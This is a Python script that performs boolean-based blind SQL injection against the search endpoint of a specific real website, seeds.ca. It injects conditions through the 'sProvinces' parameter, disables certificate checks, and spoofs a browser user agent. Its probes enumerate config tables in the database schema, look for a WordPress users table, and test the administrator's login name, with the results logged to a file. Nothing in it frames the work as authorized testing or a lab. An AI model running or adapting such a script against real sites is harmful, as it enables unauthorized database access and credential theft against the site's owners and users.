import json,sys,requests
requests.packages.urllib3.disable_warnings()
sl=sys.argv[1] if len(sys.argv)>1 else "O"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"
S=requests.Session(); S.headers.update({"User-Agent":UA,"Accept":"application/json,*/*"})
B="https://seeds.ca/app/q/index.php"
def log(*a): print(*a,flush=True)
def call(cond):
    v="ON') OR ("+cond
    try: r=S.post(B,data={"qcmd":"srcSources","qfmt":"json","sProvinces":v},timeout=40,verify=False)
    except Exception as e: return {"err":str(e)[:90]}
    return {"s":r.status_code,"len":len(r.text)}
T={
"O":[("eqconfig","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name='config')>0 AND '1"),
     ("slc","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name LIKE 'sl_config%')>0 AND '1"),
     ("sitec","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name LIKE 'site_config%')>0 AND '1"),
     ("seedsc","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name LIKE 'seeds_config%')>0 AND '1"),
     ("undc","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name LIKE '%\_config')>0 AND '1"),
     ("manyc","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name LIKE '%config%')>1 AND '1"),
     ("wp_in_seeds","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds' AND table_name='wp_users')>0 AND '1"),
     ("wpschema","(SELECT table_schema FROM information_schema.tables WHERE table_name='wp_users' LIMIT 1)='seeds"),
     ("wplogin","(SELECT user_login FROM seeds.wp_users WHERE ID=1)='bob")],
}
out={"slice":sl,"res":{}}
for tag,cond in T[sl]:
    rec=call(cond); out["res"][tag]={"cond":cond,**rec}; log("REQ",tag,"len",rec.get("len"),rec.get("s"),rec.get("err",""))
json.dump(out,open("seeds11_out_%s.json"%sl,"w"),indent=1); log("DONE")
